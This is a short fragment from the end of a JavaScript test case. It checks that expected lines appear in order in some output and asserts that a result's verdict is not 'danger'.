  for (const line of wanted) { const found = lines.indexOf(line, at); assert.ok(found >= 0, `${line} is missing in ${lines.slice(at, at + 3).join(" / ")}`); at = found + 1; }
  assert.notEqual(result.verdict, "danger");
});
